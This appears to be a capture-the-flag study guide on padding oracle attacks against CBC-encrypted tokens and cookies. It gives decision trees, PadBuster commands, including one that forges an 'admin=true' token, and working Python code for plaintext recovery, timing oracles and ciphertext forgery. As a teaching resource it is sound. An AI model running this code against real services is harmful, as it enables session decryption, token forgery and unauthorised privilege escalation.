## Padding Oracle Attacks

### Overview

Padding oracle challenges exploit a decryption endpoint that reveals — through distinct error messages, response codes, or timing — whether decrypted ciphertext has *valid PKCS#7 padding*, without needing to reveal anything else about the plaintext. Given such an oracle and CBC-mode ciphertext, an attacker can recover the entire plaintext (and even encrypt arbitrary new messages) purely through padding validity queries, without ever knowing the key. This is closely related to the CBC branch covered under Block Cipher Mode Weaknesses but warrants its own systematic treatment given how frequently it appears as a standalone web/network challenge.

### File/Artifact Identification

**Key Points**
- There's no file signature — identification is entirely behavioral: does a decryption endpoint exist, and does it leak padding-validity information distinguishably from other errors?
- The classic real-world instances (ASP.NET, various cookie/token schemes) are directly instructive for CTF framing: encrypted session tokens, encrypted cookies, or encrypted API parameters are the most common vehicles.

**Diagnostic signal table**

| Observation | Implication |
|---|---|
| Decryption endpoint returns distinct error for "bad padding" vs "valid padding but garbage data" | Classic explicit padding oracle |
| Endpoint always returns generic error but response time differs measurably | Timing-based padding oracle |
| Encrypted value is base64/hex, length is multiple of 16 (AES block size) | CBC mode likely; oracle attack structurally applicable |
| Application decrypts a cookie/token and crashes/500s differently based on content validity | Padding oracle via exception-type side channel |
| No decryption endpoint exposed at all, only encryption | Padding oracle not directly applicable; different attack needed |

**Command cheatsheet**
```bash
curl -X POST http://target/decrypt -d "data=$CIPHERTEXT_B64" -w "\nStatus: %{http_code}\nTime: %{time_total}\n"
# repeat with deliberately corrupted last byte, compare status/timing/body
```

### Decision Tree

```mermaid
flowchart TD
    A[Decryption endpoint identified, CBC-mode ciphertext suspected] --> B[Submit ciphertext with corrupted final block]
    B --> C{Response distinguishes padding-error from other errors explicitly?}
    C -- Yes, clear distinct error/status --> D[Explicit oracle confirmed]
    C -- No, generic/identical error --> E{Response body length or structure subtly differs?}

    E -- Yes --> F[Body-based oracle: use structural diff as signal]
    E -- No --> G{Response timing differs measurably between error types?}

    G -- Yes --> H[Timing oracle: noisier but still exploitable]
    G -- No --> I{Any other side channel - response headers, redirect behavior?}

    I -- Yes --> J[Custom side-channel oracle: adapt attack to that signal]
    I -- No --> K[No usable oracle: padding oracle attack not viable, reconsider]

    D --> L[Run full block-by-block byte recovery]
    F --> L
    H --> L
    J --> L

    L --> M{Goal is decryption, or encryption forgery?}
    M -- Decryption of existing ciphertext --> N[Standard padding oracle decrypt]
    M -- Forge new valid ciphertext for chosen plaintext --> O[Padding oracle encryption: craft ciphertext block-by-block for arbitrary plaintext]
```

### Investigative Question Sequence

1. **Does a decryption/processing endpoint exist that accepts attacker-modifiable ciphertext?** — Without this, there's no oracle to query at all; this must exist for the attack to apply.
2. **What exactly distinguishes a padding error from any other kind of failure?** — Could be HTTP status code, error message text, response body length, response time, or even presence/absence of a Set-Cookie header — identify the precise signal before automating anything.
3. **Is the signal deterministic, or noisy (requiring multiple queries per byte to be confident)?** — Timing-based oracles especially require averaging over repeated requests to overcome network jitter.
4. **Is the ciphertext length a clean multiple of the block size (16 for AES)?** — Confirms CBC (or another padded block mode) is genuinely in play rather than a stream-like construction where padding oracle attacks don't apply.
5. **Is the IV known/available, or only the ciphertext?** — Without the IV, the very first plaintext block cannot be recovered (though all subsequent blocks still can, since the attack technique for block N only depends on ciphertext block N-1).
6. **Is the goal decryption of existing ciphertext, or forging new ciphertext for chosen plaintext?** — Both are achievable via the same oracle, but the construction procedure differs: decryption recovers intermediate values working backward from known ciphertext, while encryption uses those recovered intermediate-value techniques forward to construct arbitrary new ciphertext.
7. **How many requests per byte is the oracle rate-limited to, and does that make manual/naive querying impractical?** — May require optimizing query count (e.g., checking most-likely padding values first) or distributing requests if rate limits are aggressive.

### Tool-and-Command Cheatsheet

**Key Points**

*PadBuster — the standard automated tool*
```bash
padbuster http://target/decrypt "$CIPHERTEXT_B64" 16 \
  -encoding 0 \
  -cookies "session=$CIPHERTEXT_B64" \
  -error "Invalid padding"
# -encoding 0 = Base64, adjust per target's encoding
# -error specifies the string indicating a padding failure in the response body

# Once decrypted, PadBuster also supports forging new ciphertext:
padbuster http://target/decrypt "$CIPHERTEXT_B64" 16 \
  -plaintext "admin=true;role=administrator" \
  -encoding 0
```

*Custom Python implementation (full control over oracle logic)*
```python
import requests

BLOCK_SIZE = 16

def oracle(ciphertext_bytes):
    """Returns True if padding is valid, False otherwise. Customize per target."""
    resp = requests.post("http://target/decrypt", data={"token": ciphertext_bytes.hex()})
    return "padding error" not in resp.text.lower()

def decrypt_block(prev_block, target_block):
    intermediate = bytearray(BLOCK_SIZE)
    recovered = bytearray(BLOCK_SIZE)
    for pad_val in range(1, BLOCK_SIZE + 1):
        byte_pos = BLOCK_SIZE - pad_val
        found = False
        for guess in range(256):
            test_prev = bytearray(prev_block)
            test_prev[byte_pos] = guess
            for k in range(byte_pos + 1, BLOCK_SIZE):
                test_prev[k] = intermediate[k] ^ pad_val
            if oracle(bytes(test_prev) + target_block):
                # Verify not a false positive at the final byte position
                if pad_val == 1:
                    test_prev2 = bytearray(test_prev)
                    test_prev2[byte_pos - 1] ^= 0xFF
                    if not oracle(bytes(test_prev2) + target_block):
                        continue
                intermediate[byte_pos] = guess ^ pad_val
                recovered[byte_pos] = intermediate[byte_pos] ^ prev_block[byte_pos]
                found = True
                break
        if not found:
            raise Exception(f"No valid byte found at position {byte_pos}, pad_val {pad_val}")
    return bytes(recovered)

def padding_oracle_decrypt(iv, ciphertext):
    blocks = [iv] + [ciphertext[i:i+BLOCK_SIZE] for i in range(0, len(ciphertext), BLOCK_SIZE)]
    plaintext = b''
    for i in range(1, len(blocks)):
        plaintext += decrypt_block(blocks[i-1], blocks[i])
    return plaintext
```

*Timing-oracle variant (statistical, requires repeated sampling)*
```python
import time
import statistics

def timing_oracle(ciphertext_bytes, samples=10):
    times = []
    for _ in range(samples):
        start = time.perf_counter()
        requests.post("http://target/decrypt", data={"token": ciphertext_bytes.hex()})
        times.append(time.perf_counter() - start)
    return statistics.median(times)

# Compare median time against a baseline known-good and known-bad padding case
# to establish a threshold before running the full attack loop
```

*Encryption via padding oracle (forge arbitrary plaintext)*
```python
def encrypt_block_via_oracle(target_plaintext_block):
    """Constructs a fake ciphertext block C0 such that decrypting [C0, C_target] yields target_plaintext_block, given any C_target."""
    fake_prev = bytearray(BLOCK_SIZE)
    intermediate = bytearray(BLOCK_SIZE)
    # Use the same padding oracle byte-recovery loop, but treat the RECOVERED
    # intermediate values as the target for constructing new prev-block bytes:
    # C0[i] = intermediate[i] XOR target_plaintext_block[i]
    for pad_val in range(1, BLOCK_SIZE + 1):
        byte_pos = BLOCK_SIZE - pad_val
        for guess in range(256):
            test_prev = bytearray(fake_prev)
            test_prev[byte_pos] = guess
            for k in range(byte_pos + 1, BLOCK_SIZE):
                test_prev[k] = intermediate[k] ^ pad_val
            if oracle(bytes(test_prev) + b'\x00' * BLOCK_SIZE):  # target block arbitrary here
                intermediate[byte_pos] = guess ^ pad_val
                break
    final_block = bytes(i ^ p for i, p in zip(intermediate, target_plaintext_block))
    return final_block
```

### False Positive Handling Branch

**Key Points**
- The final-byte position (pad value `0x01`) is uniquely prone to false positives, since a genuine plaintext byte of `0x01` at that position also validates — this requires a specific disambiguation step.

```mermaid
flowchart TD
    A[Testing byte position for pad_val = 1] --> B[Found a guess where oracle returns valid]
    B --> C{Is this the LAST byte position tested pad_val=1, byte_pos=15?}
    C -- No, earlier pad_val already confirms structure --> D[Accept result directly: unambiguous]
    C -- Yes --> E[Flip an earlier byte e.g. byte_pos-1 and retest]
    E --> F{Oracle still returns valid after the flip?}
    F -- Yes --> G[False positive: this was genuine 0x01 plaintext, not pad_val=1 - discard, keep searching]
    F -- No --> H[Confirmed: genuine pad_val=1 match]
```

```python
def verify_not_false_positive(oracle_func, test_prev, target_block, byte_pos):
    flipped = bytearray(test_prev)
    flipped[byte_pos - 1] ^= 0xFF   # corrupt an adjacent byte
    return oracle_func(bytes(flipped) + target_block)   # should now be INVALID if genuine pad_val=1
```

### Common Red Herrings, Dead Ends, Misdiagnosis Traps

- **Assuming generic error responses mean no oracle exists**: identical-looking error pages/messages can still leak information via response length (even a handful of bytes difference), timing, or subtle header differences — inspect raw HTTP responses byte-for-byte before concluding no oracle is present.
- **Missing the final-byte false-positive case**: failing to implement the disambiguation check for `pad_val=1` at the last byte position produces intermittent, hard-to-debug incorrect byte recovery that looks like a logic bug elsewhere in the implementation.
- **Assuming IV is always required and unavailable**: even without a known IV, every plaintext block *except the first* is still fully recoverable — don't abandon the entire attack if only the IV is missing; recover blocks 2 through N and treat the first block as a smaller, separate gap.
- **Rate-limit-induced false signals**: an oracle behind aggressive rate limiting may start returning generic 429 errors indistinguishable from the "invalid padding" signal — this looks like inconsistent/flaky padding behavior but is actually a request-throttling artifact; add delays or detect 429 status explicitly and retry rather than treating it as oracle output.
- **Byte-order or block-boundary miscalculation**: off-by-one errors in identifying which ciphertext block precedes which target block are extremely easy to introduce, especially when handling the IV as "block 0" inconsistently across the implementation — verify block indexing carefully against a known-working test vector before trusting results on the real target.
- **Forgetting encryption (forgery) is possible, not just decryption**: many solvers stop at "I can decrypt the given ciphertext" without realizing the same oracle allows constructing entirely new valid ciphertext for chosen plaintext — if the challenge goal is privilege escalation via a forged token rather than just reading an existing secret, the encryption-direction technique is required.
- **Timing oracle threshold miscalibration**: setting the valid/invalid timing threshold based on too few samples produces unreliable classification — always establish the threshold using clearly-known-good and clearly-known-bad test cases first, with sufficient sample averaging, before running the full attack against unknown bytes.

### Getting Unstuck Checklist

- If the oracle signal seems inconsistent, capture and diff raw HTTP responses (headers included, not just body) between a hand-crafted valid-padding and invalid-padding request to find the actual distinguishing signal.
- Verify block-indexing logic against Cryptopals-style known-answer test vectors before running the attack against a live, unknown target — an implementation bug here is far more likely than the target being genuinely resistant.
- If PadBuster fails to auto-detect the error string, run it in verbose mode and manually inspect a few raw responses to identify the correct `-error` string or switch to a custom script with explicit oracle logic.
- For a timing oracle producing noisy results, increase per-request sample count and use median (not mean) timing to reduce the impact of occasional network/server jitter outliers.
- If only decryption (not encryption/forgery) succeeds and the challenge seems to require privilege escalation, revisit whether the encryption-direction technique needs to be implemented rather than assuming decryption alone is sufficient.
- If progress stalls partway through a block with no valid guess found at some byte position, double check the intermediate-value accumulation logic for later byte positions — a single earlier error propagates and breaks every subsequent byte in that block.
- When rate limiting is suspected, add explicit detection for throttling responses (429 status, specific error text) and retry with backoff rather than letting throttled requests corrupt the oracle's binary valid/invalid signal.

**Related Topics**
- Cryptography — Block Cipher Mode Weaknesses
- Cryptography — Stream Cipher and Nonce Reuse Attacks
- Web Exploitation — Authentication Bypass
- Web Exploitation — Session/Cookie Manipulation
- Network — C2 Beacon Analysis (adjacent side-channel/timing analysis techniques)